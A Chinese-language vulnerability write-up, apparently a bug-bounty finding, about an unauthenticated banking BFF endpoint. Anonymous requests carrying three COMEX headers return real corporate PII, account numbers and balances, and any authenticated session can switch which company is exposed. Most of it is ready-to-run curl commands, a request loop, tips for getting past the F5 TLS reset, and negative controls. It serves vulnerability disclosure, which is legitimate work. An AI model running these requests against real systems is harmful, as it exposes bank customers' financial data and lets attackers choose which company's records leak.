# OBE 企业网银 financiaciones BFF：匿名默认企业 = 服务端共享可变状态

> 数据面（匿名读真实企业 PII/账户/余额）与既有 OBE 匿名 BFF 未授权条目同源；**本条增量是机制**：匿名者看到的默认企业不是固定 demo，而是由最近一次有效认证请求写入的共享状态，可被任意持权会话双向改写、持久生效。归为 unauthorized（跨租户数据可见性操控，本质是 logic flaw）。

## 1. 接口与前置

```http
GET /obe/modulos/comercio-exterior/financiaciones/api/v1.0/companies/company HTTP/1.1
Host: <OBE_HOST>
X-Canal: COMEX
X-Aplicacion: COMEX
X-Usuario: COMEX
Accept: application/json
```

- 匿名读取：只要上面三个 COMEX 头，**零 Cookie、零 Authorization**。
- 改写共享态：需要任意一个可解析的企业 `Authorization: Bearer <JWT>`（不要求特殊角色）。
- 环境：必须 `curl --noproxy '*'`；用 python requests 直连会被前置 F5 在 TLS 层 RST。限速 ≥3.5s/发。
- 全程只读 GET；认证请求仅用于驱动服务端上下文，不调任何写业务接口。

## 2. 基线：匿名读当前默认企业

```bash
curl -sk --noproxy '*' -D a0.hdr -o a0.body \
  -H 'X-Canal: COMEX' -H 'X-Aplicacion: COMEX' -H 'X-Usuario: COMEX' \
  -H 'Accept: application/json' \
  'https://<OBE_HOST>/obe/modulos/comercio-exterior/financiaciones/api/v1.0/companies/company'
```

```http
HTTP/1.1 200
content-type: application/json
content-length: 1007

{"businessName":"<企业B>","cuit":"<CUIT>","...":"账户号/unified_identifie/余额 amount/完整地址" ...}
```

记录响应长度与 `sha16`。

## 3. 用企业A的 Bearer 连发 6 发（覆盖多实例）

```bash
for i in $(seq 6); do
  curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
    -H 'X-Canal: COMEX' -H 'X-Aplicacion: COMEX' -H 'X-Usuario: COMEX' \
    -H "Authorization: Bearer <企业A JWT>" -H 'Accept: application/json' \
    'https://<OBE_HOST>/obe/modulos/comercio-exterior/financiaciones/api/v1.0/companies/company'
  sleep 3.5
done
```

每发 200，返回企业A画像（这本身是正常的鉴权行为）。

## 4. 回到匿名请求连发 4~8 发（核心）

重复第 2 步命令。

```http
HTTP/1.1 200
content-length: 1011      ← 与企业A一致
sha16 = <企业A的sha>
businessName = "<企业A>"
```

本例实测 **8/8 全部指向企业A**。说明匿名默认企业已被上一步的认证请求改写。

## 5. 双向 + 持久判据

| 动作 | 期望 |
|---|---|
| 连发 6 发 Bearer<企业B>，再匿名 4~8 发 | 匿名全部变为企业B（本例 8/8），响应长度/sha 切换 |
| 等待 ≥95s 后匿名再发 3 发 | 仍为企业B（本例 3/3，未回落） |
| 再切回企业A | 同样成立（本例第 2 轮 4/4） |

→ 可双向、可重复、持久，且随不同认证身份连续改写。

## 6. 负控（排除按 cookie / 按源 IP / 通配注入）

| 负控 | 响应 | 说明 |
|---|---|---|
| `Authorization: Bearer 11111111-2222-3333-4444-555555555555` | 200，与匿名态同 sha | 无效令牌**回落匿名**，不是 401 |
| 随机子路径 `/companies/<rand>` | 404 / 0B | 命中真实路由，非 catch-all |
| 两个独立 cookie jar 交替 | 同主体 | 非按 cookie 粘连 |
| 代理出口与直连各 1~2 发 | 同 sha | 服务端全局态，非按源 IP |

## 7. 成立判据（缺一不可）

1. 匿名可读到真实企业 PII / 账户 / 余额；
2. 认证会话请求后，匿名响应指向该企业；
3. 可双向切回、可重复多轮、持久 ≥95s；
4. 无效 Bearer 回落匿名、随机子路径 404、不同 cookie jar/出口同主体。

四条全中才叫「共享可变状态」；只中 1) 只是普通匿名数据泄露（归既有 OBE BFF 未授权条目），不要夸大。

## 8. 失败常见原因

- **TLS RST / 空响应**：python requests 直连被 F5 重置 → 改 `curl --noproxy '*'`。
- **匿名响应始终同一企业、不随认证请求变化**：该后端有独立 anon 上下文或缓存 → 本机制不成立（或需更长间隔、更多发覆盖全部实例）。
- **假 200**：未 `--noproxy`，打到本机代理页。
- **403 / 401**：漏了三个 COMEX 头。

## 9. 影响

匿名者看到的真实企业 PII / 账户 / 余额，其指向对象由任意登录企业会话控制 —— 攻击者可让匿名面（或被缓存/被第三方引用的匿名视图）持续展示指定企业的资料，构成跨租户数据可见性操控。与同模块匿名数据泄露叠加时，可持续指定泄露哪家企业。

## 10. 脱敏

企业名、CUIT、账户号、余额一律以 `<企业A>` / `<企业B>` / `<REDACTED>` 占位；实际 JWT 不入库。